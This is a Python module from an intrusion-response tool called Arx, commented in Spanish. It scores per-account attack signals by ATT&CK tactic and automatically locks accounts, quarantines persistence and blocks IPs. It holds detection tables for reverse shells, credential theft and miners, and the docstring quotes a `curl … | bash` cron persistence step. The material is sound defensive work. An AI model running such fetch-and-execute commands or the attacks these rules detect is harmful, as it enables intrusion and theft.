"""Arx · intrusion: cuando las señales deterministas dicen «intrusión», Arx actúa en el acto (0.1.0).

Origen: en pruebas, 8 de diciembre. Un bot entró por SSH con una contraseña débil en la cuenta `test`, dejó su
programa en /var/tmp/.update-logs y persistencia en cron (`curl … | bash`). Arx vio cada paso a tiempo (el acceso nuevo,
el binario sospechoso a los 38 s, el crontab) pero cada uno por separado, y lo serio («bloquear la cuenta», «quitar la
persistencia») esperaba la palabra de una persona que no estaba, y el bot siguió corriendo.

Aquí los hallazgos se agrupan por ACTOR (la cuenta a la que se atribuyen: la que entró, la dueña del proceso, la que
escribió el crontab o puso el bit) en una ventana de 24 h, y cada uno aporta una CLASE de señal: acceso, ejecución,
persistencia, escalada, evasión, impacto. Una cuenta sin privilegios que hace cosas de atacante no es un usuario
legítimo con un mal día: ningún usuario normal planta persistencia, prueba a hacerse root, ejecuta binarios ofuscados
de sitios ocultos, mina, abre túneles o cifra en masa. Con la intrusión CONFIRMADA (por reglas, nunca por un modelo):

  · se guarda como evidencia el programa de cada proceso implicado;
  · la cuenta se bloquea (contraseña y llaves) y se cierra todo lo que corre bajo ella, si puede entrar al sistema; una
    cuenta de servicio (www-data) no se bloquea —tumbaría el servicio—: se terminan sus procesos implicados;
  · su persistencia se neutraliza (lo plantado, a la cuarentena; lo cambiado, de vuelta desde la bóveda);
  · se bloquean sus IP de origen;
  · queda un incidente crítico con todo lo hecho y cómo deshacerlo (arx unlock, arx restore, arx undo).

Mejor pedir perdón que pedir permiso cuando todo dice que es un ataque: todo lo anterior es reversible salvo terminar un
proceso, y su programa queda guardado. Lo que sigue pendiente con señales fuertes y nadie contesta en
`autonomy.decide_after_s` (60 s) también se ejecuta. Nunca: root, la última cuenta de administración, el propio Arx;
para una cuenta de administración la evidencia exigida es mayor; como mucho MAX_PER_HOUR contenciones por hora.
`autonomy.mode: assisted` vuelve a lo de antes (todo espera tu palabra); sin --enforce, solo se dice lo que se haría.
"""
from __future__ import annotations

import itertools
import os
import pwd
import re
import threading
import time
from datetime import datetime, timedelta, timezone

from arx import config, fswalk, memo, runcmd
from arx.i18n import tr
from arx.modules import fusefence, riskbook, vitals
from arx.textio import textlines

WINDOW_S = 24 * 3600
DECIDE_AFTER_S = 60
# Tras una contención, la cuenta empieza una historia nueva: si algo suyo vuelve a CORRER (lo desbloqueaste y el
# atacante volvió; un webshell que se reexplota en una cuenta de servicio, que no se bloquea) pasados estos segundos,
# se contiene otra vez. Lo que solo «queda» (el acceso ya visto) no basta: nada de bucles.
RECONTAIN_AFTER_S = 300
MAX_PER_HOUR = 3
MAX_SIGNALS = 40

ACCESS, EXEC, PERSIST, PRIVESC, EVASION, IMPACT = "access", "exec", "persist", "privesc", "evasion", "impact"
DISCOVERY = "discovery"   # rc9: explorar la red desde dentro (otra clase: con ejecutar algo de /tmp, ya son dos)
# Revisión 0.1.2, 02-H4 (OWASP LLM06, NIST AI RMF GOVERN-1.3): la señal del cazador con IA (`ai_hunt`) tomaba la clase
# de la táctica que ESCRIBÍA el modelo; dos cazas («persistence», «discovery») sobre una cuenta con un acceso adivinado
# eran dos clases con una grave → intrusión confirmada → contención, decidida por el texto. Ahora es una clase propia,
# AI, que no cuenta en la regla de las clases, vale una sola señal viva por cuenta (la nueva reemplaza a la vieja) y
# solo suma puntos a una historia que ya tiene una señal grave determinista. «Sola nunca confirma» lo impone el código.
AI = "ai"
_PERSIST_GROUPS = {"cron", "cron_spool", "at_jobs", "anacron", "systemd", "systemd_user", "user_shell_init",
                   "shell_init", "shell_init_rhel", "authorized_keys_users", "authorized_keys_root", "rc_local",
                   "rc_local_rhel", "motd", "udev", "kmod_conf", "ld_preload", "pam", "pam_modules",
                   "pam_modules_local"}
_PRIVESC_GROUPS = {"sudoers", "sudoers_d", "passwd"}
# 0.1.2 · cobertura-red (revisión 0.1.2, 06-H2…H12): las clases nuevas (credenciales y mando y control: hasta ahora
# las tácticas se deducían de unos pocos tipos) y lo que aporta cada hallazgo nuevo a la historia de su cuenta.
CRED, C2 = "cred", "c2"
_PERSIST_GROUPS |= {"sshrc", "python_startup", "logrotate", "net_hooks", "pam_env", "boot", "boot_menu", "gitconfig",
                     "net_ifupdown", "unit_files"}
_PRIVESC_GROUPS |= {"polkit"}
# tipo → (clase, fuerza máxima, táctica)
_COB_RED = {"imds_access": ("cred", 4, "TA0006"), "beacon": ("c2", 3, "TA0011"), "dns_tunnel": ("c2", 3, "TA0011"),
            "c2_command": ("c2", 3, "TA0011"), "dns_over_https": ("c2", 2, "TA0011"), "ssh_lateral": ("discovery", 3, "TA0008"),
            "webshell_invoked": ("exec", 4, "TA0002"), "web_script_modified": ("exec", 4, "TA0003"),
            "web_page_modified": ("exec", 3, "TA0003"), "web_memory_code": ("exec", 4, "TA0003"),
            "unit_power": ("exec", 3, "TA0002"),
            "access_key_unknown": ("cred", 4, "TA0006"), "access_unlogged": ("cred", 4, "TA0006"),
            "access_password_unmatched": ("cred", 4, "TA0006")}
# 0.1.2 · canarios (decisión 5 de la revisión de la pista): el eco externo de un cebo que una cuenta LEYÓ aquí según
# auditd (canaries.note_audit; nunca un barrido de ≥ 3 cebos ni un programa de respaldo) es una clase propia, fuerza 3,
# credenciales robadas usadas fuera. Sola no confirma (no es inequívoca: puede ser el administrador probando su cebo);
# con otra clase de la misma cuenta (un acceso desde un sitio nuevo, algo ejecutado desde /tmp), es una intrusión.
CANARY = "canary"
_CANARY_KINDS = {"canary_echo": (CANARY, 3, "TA0006")}
_EVASION_KINDS = {"log_tamper", "audit_blind", "mac_weakened", "firewall_reset", "self_tamper", "self_stopped",
                  "log_injection", "web_log_forged", "own_mark_foreign", "firewall_weakened", "sysctl_weakened",
                  "kernel_switch"}
_SEV = {"info": 0, "low": 1, "med": 2, "high": 3, "crit": 4}
_lock = threading.Lock()                 # el barrido y el vigía de exec escriben el mismo estado
PRIV_TTL_S = 600
_priv_cache = memo.Memo(ttl=PRIV_TTL_S, retry=2.0, retry_max=60.0)   # solo lo sabido (memo)
_unattributed: dict[str, float] = {}     # huellas sin actor: no volver a recorrer /proc por ellas en cada barrido
UNATTRIBUTED_TTL_S = 600
_CRONTAB_RE = re.compile(r"^/var/spool/cron/(?:crontabs/)?([a-z_][a-z0-9_.-]{0,31})$")
_HOME_RE = re.compile(r"^/home/([a-z_][a-z0-9_.-]{0,31})/")


def _now() -> datetime:
    return datetime.now(timezone.utc)


def _capped(d: dict, user: str) -> bool:
    """¿Ya se contuvieron MAX_PER_HOUR cuentas en la hora? La misma cuenta contenida otra vez cuenta una sola: quien
    vuelve a actuar desde la suya no gasta el sitio de las demás."""
    seen = [c.get("user") if isinstance(c, dict) else None for c in d["contained"]]
    return user not in seen and len({u for u in seen if u}) + seen.count(None) >= MAX_PER_HOUR


def _over_cap(user: str, actor: dict, cfg: dict | None, enforce: bool, now: datetime) -> None:
    """Una intrusión confirmada que no cabe en la hora: se dice y, mientras tanto, se contiene de forma reversible (sus
    procesos señalados y, si es una cuenta de usuario, sus sesiones congeladas). Una vez por hora y cuenta."""
    from arx.modules import response
    last = _when(actor.get("capped_at"))
    if last is not None and (now - last).total_seconds() < 3600:
        return
    actor["capped_at"] = now.isoformat()
    done = ""
    if enforce:
        try:
            done = response.hold_account(user, [s["finding"] for s in actor.get("signals") or []
                                                if isinstance(s.get("finding"), dict)], cfg, now)
        except Exception as _err:  # noqa: BLE001 - se dice igual
            from arx.modules import vitals
            vitals.swallowed("intrusion._over_cap", _err)
    response.record({"kind": "intrusion_brake", "sev": "high", "target": {"user": user},
                     "detail": tr("intrusion confirmed on {user}, but Arx already contained {n} in the last "
                                  "hour: waiting for you", user=user, n=MAX_PER_HOUR),
                     **({"result": done} if done else {})})


def settings(cfg: dict | None) -> dict:
    a = (cfg or {}).get("autonomy") or {}
    mode = a.get("mode") if a.get("mode") in ("autonomous", "assisted") else "autonomous"
    try:
        after = max(0, int(a.get("decide_after_s", DECIDE_AFTER_S)))
    except (TypeError, ValueError):
        after = DECIDE_AFTER_S
    return {"mode": mode, "decide_after_s": after}


# ── quién es el actor ────────────────────────────────────────────────────────
def _name_of_uid(uid) -> str | None:
    try:
        return pwd.getpwuid(int(uid)).pw_name
    except (KeyError, ValueError, TypeError):
        return None


def _owner_of_pid(pid) -> str | None:
    try:
        with open(f"/proc/{int(pid)}/status", encoding="utf-8", errors="replace", newline="\n") as f:
            for line in f:
                if line.startswith("Uid:"):
                    return _name_of_uid(line.split()[1])
    except (OSError, ValueError, TypeError):
        pass
    return None


def _pids_of(target: dict) -> list[int]:
    pids = [p for p in (target.get("pids") or []) if isinstance(p, int)]
    if isinstance(target.get("pid"), int):
        pids.append(target["pid"])
    if not pids and str(target.get("exe") or "").startswith("/"):
        from arx.modules import response
        try:
            pids = response._pids_for_exe(str(target["exe"]))[:8]
        except Exception:  # noqa: BLE001
            pids = []
    return pids


def actor_of(finding: dict) -> tuple[str | None, list[str]]:
    """(cuenta a la que se atribuye el hallazgo, IP de origen que trae). None si no se puede atribuir."""
    kind = finding.get("kind")
    t = finding.get("target") if isinstance(finding.get("target"), dict) else {}
    if kind == "login_users":
        user, _, ip = str(t.get("user") or "").partition("@")
        return (user or None), (_verified_origins(user, ip, finding) if user else [])
    if kind in ("credential_guessed", "service_login_new"):
        user, _, ip = str(t.get("user") or "").partition("@")
        ips = [ip or str(t.get("ip") or "")]
        return (user.strip("?") or None), [i for i in ips if i]   # "?": the service does not say which account
    if kind in ("local_auth_failure", "outbound_sweep", "ai_hunt", "web_log_forged"):   # L2-3: la cuenta que forjó
        return (str(t.get("user") or "") or None), []
    if kind in _COB_RED and t.get("user"):   # 0.1.2 · cobertura-red: la cuenta que hizo la petición o la conexión
        return str(t["user"]), ([str(t["ip"])] if kind == "webshell_invoked" and t.get("ip") else [])
    if kind in _CANARY_KINDS and t.get("user"):   # 0.1.2 · canarios: la cuenta que leyó el cebo (auditd) y su origen
        return str(t["user"]), ([str(t["session_origin"])] if t.get("session_origin") else [])
    if kind in ("kernel_code_denied", "kernel_code_load", "kernel_module_new", "kernel_module_request") and \
            t.get("user"):   # rc10: la cuenta de la sesión; 0.1.2: la que hizo cargar o pidió un módulo
        return str(t["user"]), []
    if kind == "attack_tool" and t.get("user"):   # la cuenta con la que se entró (loginuid), o la del servicio
        return str(t["user"]), []
    if kind in ("gate_denied", "gate_would_deny") and t.get("user"):   # B2: la sesión de una cuenta sin administración
        return str(t["user"]), []
    if kind in KERNEL_COVER_KINDS and t.get("user"):   # 0.1.2 (idea B): la cuenta de ORIGEN, aunque ahora sea root
        return str(t["user"]), []
    if kind in ("suid_new", "sgid_new", "sensitive_denied", "ptrace_attach") and t.get("uid") not in (None, ""):
        name = _name_of_uid(t.get("uid"))
        if name:
            return name, []
    if kind == "integrity":
        path = str(t.get("path") or "")
        m = _CRONTAB_RE.match(path) or _HOME_RE.match(path)
        if m:
            return m.group(1), []
        # quien escribió, según auditd: la cuenta con la que se ENTRÓ (auid, sobrevive a sudo y a un exploit), si no,
        # la que escribía (uid); root sin sesión de nadie no es un actor al que contener
        for w in reversed(finding.get("by") or []):
            if not isinstance(w, dict):
                continue
            auid = str(w.get("auid", ""))
            uid = auid if auid not in ("", "?", "4294967295", "-1") else str(w.get("uid", ""))
            name = _name_of_uid(uid) if uid.isdigit() else None
            if name and name != "root":
                return name, []
        return None, []
    # tmpleak3: con el inicio del proceso en el hallazgo, la cuenta sale de ESE proceso (el inicio en ticks antes y
    # después de leerla); un hallazgo se mira barridos después, y su pid puede ser ya de otro usuario. Sin él, como antes
    start = t.get("start") if isinstance(t.get("start"), int) and not isinstance(t.get("start"), bool) else None
    for pid in _pids_of(t):
        birth = start if pid == t.get("pid") else None
        if not _same_birth(pid, birth):
            continue
        owner = _owner_of_pid(pid)
        origin = None
        if owner == "root":
            # 0.1.2 (idea B, revisión 0.1.2 anexo 06): un root que desciende de una escalada sin razón sigue siendo de la
            # cuenta que la hizo (`test` que se hizo root sigue siendo `test`): lo que haga cuenta en su historia
            try:
                from arx.modules import privwatch
                origin = privwatch.origin_of(pid)
            except Exception:  # noqa: BLE001
                origin = None
        if not _same_birth(pid, birth):
            continue
        if origin:
            return origin, []
        if owner:
            return owner, []
    return None, []


def _same_birth(pid: int, birth: int | None) -> bool:
    """¿Sigue siendo el proceso que nació en `birth` (ticks)? Sin inicio que comparar, o si ya no está, no se sabe: sí
    (lo que se lea de él fallará igual)."""
    if birth is None:
        return True
    from arx.modules import procsig
    now = procsig.birth_of(pid)
    return now is None or now == birth


def _verified_origins(user: str, ip: str, finding: dict) -> list[str]:
    """La IP de origen de un acceso nuevo, solo si se puede creer (revisión 0.1.2, 03-H3). Un `login_users` sale de
    `who` (utmp), y con utempter cualquier usuario con un pty escribe ahí el origen que quiera: la IP del
    administrador acababa bloqueada sin plazo al confirmarse la intrusión. Vale la que escribió el sshd de root en su
    unidad (el journal: `access` con `vouched`, revisión S3), o la que el kernel o logind confirman para una sesión viva
    de esa cuenta desde ESA IP. Si no, ninguna: nunca se sustituye por las demás sesiones de la cuenta (revisión O5:
    en una cuenta compartida serían las de otras personas); el origen de la intrusión lo da, si se puede, la sesión de
    sus propios procesos (`note_session_origins`)."""
    from arx.modules import response, selfnet
    c = selfnet.canon(ip)
    for access in (finding.get("access"), (finding.get("target") or {}).get("access")):
        if c and isinstance(access, dict) and access.get("method") and access.get("vouched") \
                and selfnet.canon(access.get("origin")) == c:
            return [c]
    try:
        return [c] if c and response.has_live_session(user, c) else []
    except Exception:  # noqa: BLE001 - sin poder comprobarlo, ninguna IP: la cuenta se contiene igual
        return []


def _session_origins_of(pids: list[int], uid: int | None = None) -> list[str]:
    """Revisión O5: el origen de los procesos del actor, por SU sesión: su sessionid y loginuid (los pone el kernel)
    llevan a su sesión de logind, y de ahí a la conexión de su sshd verificado. Lo que no se puede ligar, no se da."""
    from arx.modules import response
    out: list[str] = []
    for pid in pids[:4]:
        try:
            ip = response.session_origin_of_pid(pid, uid)
        except Exception:  # noqa: BLE001
            ip = None
        if ip and ip not in out:
            out.append(ip)
    return out


def _uid_of(user: str) -> int | None:
    try:
        return pwd.getpwnam(user).pw_uid
    except KeyError:
        return None


def privilege(user: str) -> str:
    """root · admin (sudo/wheel/admin o lo que conceda sudoers) · service (uid < 1000 o sin shell) · user. En caché
    unos minutos: preguntar a sudoers cuesta un proceso por cuenta."""
    return _priv_cache.get(user, lambda: _privilege(user), "admin")


def _privilege(user: str) -> str:
    if user == "root":
        return "root"
    try:
        p = pwd.getpwnam(user)
    except KeyError:
        return "unknown"
    if p.pw_uid == 0:
        return "root"
    from arx.modules import response
    try:
        got = response._admin_accounts()
    except Exception:  # noqa: BLE001 - sin saberlo, como si lo fuera: se exige más (y no se recuerda)
        return memo.Partial("admin")
    if user in got:
        return memo.Partial("admin") if user in (getattr(got, "unsure", None) or ()) else "admin"
    if p.pw_uid < 1000 or p.pw_shell.endswith(("nologin", "false")):
        return "service"
    return "user"


# ── qué clase de señal es ────────────────────────────────────────────────────
def signal_of(finding: dict) -> tuple[str, int] | None:
    """(clase, fuerza 1-4) de un hallazgo, o None si no es señal de intrusión."""
    kind, sev = finding.get("kind"), _SEV.get(str(finding.get("sev")), 0)
    t = finding.get("target") if isinstance(finding.get("target"), dict) else {}
    if sev < 2:
        return None
    if kind in ("login_users", "credential_guessed"):
        return ACCESS, sev
    if kind == "service_login_new":
        return ACCESS, 2
    if kind in ("executables", "processes"):
        # sin señales de daño no es señal; con daño débil (solo «nuevo»), cuenta la clase pero no basta para confirmar
        if not finding.get("harm"):
            return None
        return EXEC, (sev if _strong_harm(finding) else min(sev, 2))
    if kind == "webshell_file" and t.get("writer") in ("unknown", "other"):
        return None   # quien sube su web, o una tarea suya que la despliega: se avisa, y no sostiene una intrusión
    if kind in ("fileless_exec", "reverse_shell", "unexpected_exec", "webshell_file", "attack_tool"):
        return EXEC, sev
    if kind == "ai_hunt":   # rc10 + 02-H4 (ia): lo que verificó el cazador con IA tiene su clase propia, nunca más que grave
        return AI, min(sev, 3)
    if kind == "kernel_code_denied":   # rc10: meter código en el kernel desde una sesión (negado): un rootkit
        return EVASION, 4
    if kind in KERNEL_COVER_KINDS:     # 0.1.2 · cobertura-kernel
        # revisión 0.1.2 (bloque 3, O5): lo de una sesión de administración, o de una que no se pudo comprobar, queda en la
        # línea de tiempo para la persona y fuera de las historias; y ninguna cuenta se contiene por una señal del
        # núcleo sin haber comprobado si administra
        if t.get("admin") or t.get("session") in ("admin", "unknown", "unit") or \
                ("account_admin" in t and t.get("account_admin") is None):
            return None
        if t.get("via") == "content":
            # quien ejecutó un programa cambiado puede no ser quien lo cambió: grave en su historia, no la decide solo
            return _KERNEL_COVER_CLASS[kind], min(sev, 3)
        if t.get("via") == "unseen":   # pudo dárselo doas o pkexec, y no se vio cuál: evidencia, no confirma nada
            return _KERNEL_COVER_CLASS[kind], min(sev, 2)
        return _KERNEL_COVER_CLASS[kind], sev
    if kind == "kernel_code_load" and sev >= 3:
        return EVASION, 3
    if kind in _CANARY_KINDS:   # 0.1.2 · canarios: solo con la cuenta que lo leyó aquí desde una sesión de entrada
        cls, cap, _tac = _CANARY_KINDS[kind]
        if not t.get("user"):
            return None
        # verificación de la pista (T3): grave solo si la sesión que lo leyó se ligó a su origen SSH; si no, evidencia
        return cls, (min(sev, cap) if t.get("session_origin") else min(sev, 2))
    if kind in _COB_RED:   # 0.1.2 · cobertura-red
        cls, cap, _tac = _COB_RED[kind]
        if kind == "imds_access" and (str(t.get("principal") or "").startswith("unit:") or
                                      (t.get("user") and privilege(str(t["user"])) == "service")):
            # un SDK de un servicio pide token y credenciales por diseño: débil; confirma solo con algo grave (O4). Ronda
            # 3: también desde cualquier principal de una cuenta de sistema (cron:www-data con WP-CLI y el SDK de S3)
            cap = 2
        if kind == "beacon" and str(t.get("principal") or "").startswith("unit:"):
            cap = 2   # un servicio habla con regularidad por diseño: débil; confirma solo con algo grave
        return cls, min(sev, cap)
    if kind == "outbound_sweep":   # rc9: explorar la red desde dentro (descubrimiento; con otra clase, una historia);
        return DISCOVERY, sev     # grave solo si fue contra la red interna desde una cuenta que no sirve nada
    if kind == "gate_denied" and t.get("user"):   # B2: intentó ejecutar desde /tmp y el gate se lo negó: es un intento
        return EXEC, sev
    if kind == "cryptominer":
        return (IMPACT, sev) if not t.get("heuristic") else None
    if kind in ("ransomware", "exfiltration", "data_out"):
        return IMPACT, sev
    if kind == "local_auth_failure":
        # una cuenta fuera de sudoers que intenta hacerse root es escalada, no un despiste; contraseñas mal escritas, leve
        return PRIVESC, (max(sev, 3) if t.get("denied") else sev)
    if kind in ("suid_new", "sgid_new", "file_caps_new", "uid0_account", "sensitive_denied",
                "ptrace_attach", "kernel_module_new", "kernel_module_request", "kernel_module_hidden"):
        return PRIVESC, sev
    if kind in ("table_emptied", "nft_table_changed"):   # la recarga del propio firewall del host no es de ninguna cuenta
        return None if t.get("unit") else (EVASION, sev)
    if kind in _EVASION_KINDS:
        return EVASION, sev
    if kind == "integrity":
        group = str(t.get("file") or "")
        if group in _PERSIST_GROUPS:
            # lo de la propia cuenta (su crontab, su ~/.bashrc, sus llaves) también lo hace un usuario legítimo: cuenta
            # la clase, y solo es grave si es descargar y ejecutar (crit en cfgsem); lo del sistema, por su gravedad
            own = _CRONTAB_RE.match(str(t.get("path") or "")) or _HOME_RE.match(str(t.get("path") or ""))
            return PERSIST, (sev if sev >= 4 or not own else min(sev, 2))
        if group in _PRIVESC_GROUPS:
            return PRIVESC, sev
        if group == "sysctl_conf":
            return EVASION, sev
    return None


# 0.1.2 · cobertura-kernel (anexo 06): la clase de cada señal nueva. Hacerse root sin razón es escalada (y, crítica,
# inequívoca); leer la memoria de sshd o usar el agente de otro, credenciales; destruir, impacto; esconder, evasión.
KERNEL_COVER_KINDS = frozenset({"uid_elevation", "gid_elevation", "memory_access", "agent_hijack", "disk_wipe",
                                "data_destruction", "service_stop", "timestomp", "hidden_mount",
                                "system_binary_modified", "bpf_load", "disk_read"})
_KERNEL_COVER_CLASS = {"uid_elevation": PRIVESC, "gid_elevation": PRIVESC, "memory_access": PRIVESC,
                       "agent_hijack": PRIVESC, "disk_wipe": IMPACT, "data_destruction": IMPACT, "service_stop": IMPACT,
                       "timestomp": EVASION, "hidden_mount": EVASION, "system_binary_modified": PERSIST,
                       "bpf_load": EVASION, "disk_read": PRIVESC}


def _strong_harm(finding: dict) -> bool:
    from arx.modules import response
    strong = {tr(x) for x in response._STRONG_HARM} | set(response._STRONG_HARM)
    return any(h in strong for h in finding.get("harm") or [])


# Lo que por sí solo ya es un ataque, venga de quien venga (salvo una cuenta de administración: ahí, con otra clase)
def _unambiguous(sig: dict) -> bool:
    # una contraseña adivinada DESDE este mismo servidor: quien la adivinó ya está dentro y ahora tiene otra cuenta
    if sig.get("kind") == "credential_guessed" and sig.get("internal"):
        return True
    return (sig["kind"] in ("reverse_shell", "ransomware") and sig["sev"] >= 3) or \
        (sig["kind"] == "attack_tool" and sig["sev"] >= 3 and bool(sig.get("u"))) or \
        (sig["kind"] in ("cryptominer", "fileless_exec") and sig["sev"] >= 4) or \
        (sig["kind"] == "integrity" and sig["cls"] == PERSIST and sig["sev"] >= 4) or \
        (sig["kind"] in ("uid_elevation", "gid_elevation", "disk_wipe", "data_destruction", "memory_access",
                         "agent_hijack") and sig["sev"] >= 4) or \
        (sig["kind"] == "webshell_invoked" and sig["sev"] >= 4)   # 0.1.2: root sin razón, la memoria de sshd, un webshell


# ── P0-2: la puntuación de la historia, por tácticas de ATT&CK, sin modelo ───
# Cada señal cuenta en UNA táctica, y cada táctica cuenta una vez, con su señal más fuerte. Los pesos son fijos y están
# documentados (docs/architecture.md): un acceso nuevo, 25; una señal débil (un programa nuevo sin daño claro, el crontab
# o el ~/.bashrc propios), 10; una grave, 35; una crítica, 45; una inequívoca por sí sola (reverse shell, ransomware,
# minero o programa en memoria críticos, una herramienta de intruso inequívoca, descargar y ejecutar plantado), 60.
# Cada táctica grave más allá de la primera suma 10: la historia (entrar, esconderse, quedarse, subir) pesa más que sus
# pasos sueltos. Umbral: 60 para una cuenta normal o de servicio; 85 para quien administra, y con ejecución, C2 o
# impacto graves en la historia. Root y lo que no se atribuye, nunca.
TA_ACCESS, TA_EXEC, TA_PERSIST, TA_PRIVESC, TA_STEALTH, TA_IMPAIR = \
    "TA0001", "TA0002", "TA0003", "TA0004", "TA0005", "TA0112"
TA_CRED, TA_DISCOVERY, TA_C2, TA_EXFIL, TA_IMPACT = "TA0006", "TA0007", "TA0011", "TA0010", "TA0040"
TA_LATERAL = "TA0008"   # 0.1.2 · cobertura-red: SSH hacia otras máquinas
TACTIC_NAMES = {TA_ACCESS: "initial access", TA_EXEC: "execution", TA_PERSIST: "persistence",
                TA_PRIVESC: "privilege escalation", TA_STEALTH: "stealth", TA_IMPAIR: "defense impairment",
                TA_CRED: "credential access", TA_DISCOVERY: "discovery", TA_C2: "command and control",
                TA_EXFIL: "exfiltration", TA_IMPACT: "impact", TA_LATERAL: "lateral movement"}
_TOOL_TACTIC = {"tunnel": TA_C2, "implant": TA_C2, "scanner": TA_DISCOVERY, "privesc_kit": TA_DISCOVERY,
                "brute": TA_CRED, "cred_theft": TA_CRED, "log_wiper": TA_IMPAIR}
TA_AI = "AI"   # 02-H4: no es una táctica de ATT&CK; cuenta aparte y nunca alarga la cadena
TACTIC_NAMES[TA_AI] = "AI hunt"
_CLS_TACTIC = {ACCESS: TA_ACCESS, EXEC: TA_EXEC, PERSIST: TA_PERSIST, PRIVESC: TA_PRIVESC, EVASION: TA_IMPAIR,
               DISCOVERY: TA_DISCOVERY,
               IMPACT: TA_IMPACT, AI: TA_AI, CRED: TA_CRED, C2: TA_C2}
POINTS_ACCESS, POINTS_WEAK, POINTS_SERIOUS, POINTS_CRIT, POINTS_UNAMBIGUOUS = 25, 10, 35, 45, 60
CHAIN_BONUS = 10
THRESHOLD = {"user": 60, "service": 60, "admin": 85}
_ADMIN_NEEDS = {TA_EXEC, TA_C2, TA_IMPACT}


def tactic_of(sig: dict) -> str:
    kind = sig.get("kind")
    if sig.get("cls") == AI or kind == "ai_hunt":
        return TA_AI   # la táctica que escribió el modelo no manda (02-H4)
    if sig.get("tactic"):
        return str(sig["tactic"])
    if kind == "attack_tool":
        return _TOOL_TACTIC.get(str(sig.get("category") or ""), TA_EXEC)
    if kind in _COB_RED:   # 0.1.2 · cobertura-red
        return _COB_RED[kind][2]
    if kind in _CANARY_KINDS:   # 0.1.2 · canarios
        return _CANARY_KINDS[kind][2]
    if kind in ("reverse_shell",):
        return TA_C2
    if kind in ("sensitive_denied", "memory_access", "agent_hijack", "disk_read"):   # 0.1.2: memoria, agentes y disco: credenciales
        return TA_CRED
    if kind in ("timestomp", "hidden_mount"):
        return TA_STEALTH
    if kind == "outbound_sweep":
        return TA_DISCOVERY
    if kind in ("exfiltration", "data_out"):
        return TA_EXFIL
    if kind == "fileless_exec":
        return TA_STEALTH
    return _CLS_TACTIC.get(sig.get("cls"), TA_EXEC)


def points(sig: dict) -> int:
    if _unambiguous(sig):
        return POINTS_UNAMBIGUOUS
    sev = int(sig.get("sev") or 0)
    if sig.get("cls") == ACCESS:
        return POINTS_ACCESS if sev >= 3 else POINTS_WEAK
    return POINTS_CRIT if sev >= 4 else POINTS_SERIOUS if sev >= 3 else POINTS_WEAK


def score(signals: list[dict]) -> tuple[int, dict[str, int]]:
    """(puntos de la historia, {táctica: puntos}) de las señales de un actor."""
    by: dict[str, int] = {}
    for sig in signals:
        t = tactic_of(sig)
        by[t] = max(by.get(t, 0), points(sig))
    serious = [t for t, p in by.items() if p >= POINTS_SERIOUS and t not in (TA_ACCESS, TA_AI)]
    return sum(by.values()) + CHAIN_BONUS * max(0, len(serious) - 1), by


def _deterministic(signals: list[dict]) -> list[dict]:
    """Las señales de las reglas (sin la del cazador con IA)."""
    return [s for s in signals if s.get("cls") != AI and s.get("kind") != "ai_hunt"]


def _serious_deterministic(signals: list[dict]) -> bool:
    """02-H4: ¿hay una señal grave de las reglas que no sea un acceso? Sin ella, lo que diga la IA no suma."""
    return any(int(s.get("sev") or 0) >= 3 and s.get("cls") != ACCESS for s in _deterministic(signals))


def _by_classes(signals: list[dict], priv: str) -> bool:
    """La regla de las clases (rc5): dos clases con una grave que no sea el acceso, o algo inequívoco; para quien
    administra, tres clases con ejecución o impacto, o lo inequívoco y otra clase. Solo con señales de las reglas:
    la del cazador con IA no es una clase (02-H4)."""
    signals = _deterministic(signals)
    classes = {s["cls"] for s in signals}
    serious = {s["cls"] for s in signals if s["sev"] >= 3 and s["cls"] != ACCESS}
    if priv == "admin":
        return (len(classes) >= 3 and bool(serious & {EXEC, IMPACT})) or \
            (any(_unambiguous(s) for s in signals) and len(classes) >= 2)
    return any(_unambiguous(s) for s in signals) or (len(classes) >= 2 and bool(serious))


def _canary_linked(signals: list[dict]) -> list[dict]:
    """0.1.2 · canarios (verificación final, X2): la señal de un cebo leído aquí y usado fuera es grave solo si la sesión
    que lo leyó vino del MISMO origen que un acceso sospechoso de esa cuenta en la ventana. Si no (alice lee su cebo
    desde casa; el fichero sale por otro lado; alice entra desde un hotel), es evidencia: no confirma con ese acceso."""
    access = {s.get("origin") for s in signals if s.get("cls") == ACCESS and s.get("origin")}
    return [{**s, "sev": 2} if s.get("cls") == CANARY and int(s.get("sev") or 0) >= 3
            and not (s.get("origin") and s["origin"] in access) else s for s in signals]


def confirmed(signals: list[dict], priv: str) -> bool:
    """¿Esto es una intrusión? La regla de las clases, y además la puntuación por tácticas de su historia (solo
    señales del propio actor, en la ventana). La puntuación nunca confirma con UNA sola clase de actividad (dos
    escáneres, o un sudo fallido y una lectura denegada, no son una historia): para eso hace falta algo inequívoco."""
    if priv in ("root", "unknown") or not signals:
        return False
    signals = _canary_linked(signals)
    det = _deterministic(signals)
    if not det:
        return False   # 02-H4: el cazador solo nunca confirma
    if _by_classes(det, priv):
        return True
    if len({s["cls"] for s in det}) < 2:
        return False
    # 02-H4: los puntos de la IA solo cuentan sobre una historia con una señal grave de las reglas, y nunca para el
    # umbral de una cuenta de administración (revisor de seguridad: acceso + grave + cazador = 95 ≥ 85)
    total, by = score(signals if _serious_deterministic(det) and priv != "admin" else det)
    if priv == "admin":
        return total >= THRESHOLD["admin"] and any(by.get(t, 0) >= POINTS_SERIOUS for t in _ADMIN_NEEDS)
    return total >= THRESHOLD.get(priv, THRESHOLD["user"])


# ── P0-1: la historia como grafo ─────────────────────────────────────────────
PROC_DEPTH = 6


def _proc_ctx(pid: int) -> dict | None:
    """Un proceso tal como era al verlo: su programa, su padre, su arranque y su sesión de auditoría (la del acceso que
    lo trajo: sobrevive a sudo y a un exploit, la pone el núcleo al entrar)."""
    try:
        with open(f"/proc/{pid}/stat", encoding="utf-8", errors="replace", newline="\n") as f:
            rest = f.read().rsplit(")", 1)[1].split()
        ppid, start = int(rest[1]), int(rest[19])
    except (OSError, ValueError, IndexError):
        return None
    out = {"pid": pid, "ppid": ppid, "start": start}
    try:
        out["exe"] = os.readlink(f"/proc/{pid}/exe").removesuffix(" (deleted)")
    except OSError:
        pass
    try:
        with open(f"/proc/{pid}/sessionid", encoding="ascii", newline="\n") as f:
            ses = f.read().strip()
        if ses and ses != "4294967295":
            out["ses"] = ses
    except OSError:
        pass
    return out


def _proc_chain(pids: list[int]) -> list[dict]:
    """El proceso y sus antepasados (hasta PROC_DEPTH o PID 1): de dónde salió lo que se vio."""
    if not pids:
        return []
    chain, pid, seen = [], pids[0], set()
    while pid and pid > 1 and pid not in seen and len(chain) < PROC_DEPTH:
        seen.add(pid)
        ctx = _proc_ctx(pid)
        if ctx is None:
            break
        chain.append(ctx)
        pid = ctx["ppid"]
    return chain


def graph(user: str, actor: dict) -> dict:
